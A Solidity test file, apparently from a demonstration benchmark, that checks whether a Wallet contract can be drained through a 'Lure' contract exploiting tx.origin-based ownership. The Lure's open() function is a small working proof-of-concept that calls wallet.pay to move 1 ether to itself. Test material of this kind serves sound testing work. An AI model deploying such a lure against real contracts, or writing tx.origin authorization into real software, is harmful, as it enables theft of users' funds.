// SPDX-License-Identifier: MIT
// Project Sentinel demonstration test. The same file runs against the vulnerable and the safe variant.
// test_preconditions must pass in both. test_claim passes only if the weakness is shown.
pragma solidity 0.8.30;

import {Wallet} from "../src/Wallet.sol";

contract Lure {
    receive() external payable {}

    function open(Wallet wallet) external {
        wallet.pay(payable(address(this)), 1 ether);
    }
}

contract ClaimTest {
    function test_preconditions() public {
        Wallet wallet = new Wallet{value: 2 ether}(tx.origin);
        Lure lure = new Lure();
        require(wallet.owner() == tx.origin, "the transaction sender owns the wallet");
        require(address(lure) != wallet.owner(), "the lure is not the owner");
        require(address(wallet).balance == 2 ether, "the wallet is funded");
    }

    function test_claim() public {
        Wallet wallet = new Wallet{value: 2 ether}(tx.origin);
        Lure lure = new Lure();
        try lure.open(wallet) {} catch {}
        require(address(lure).balance == 1 ether, "SENTINEL_CLAIM_NOT_SHOWN");
    }
}
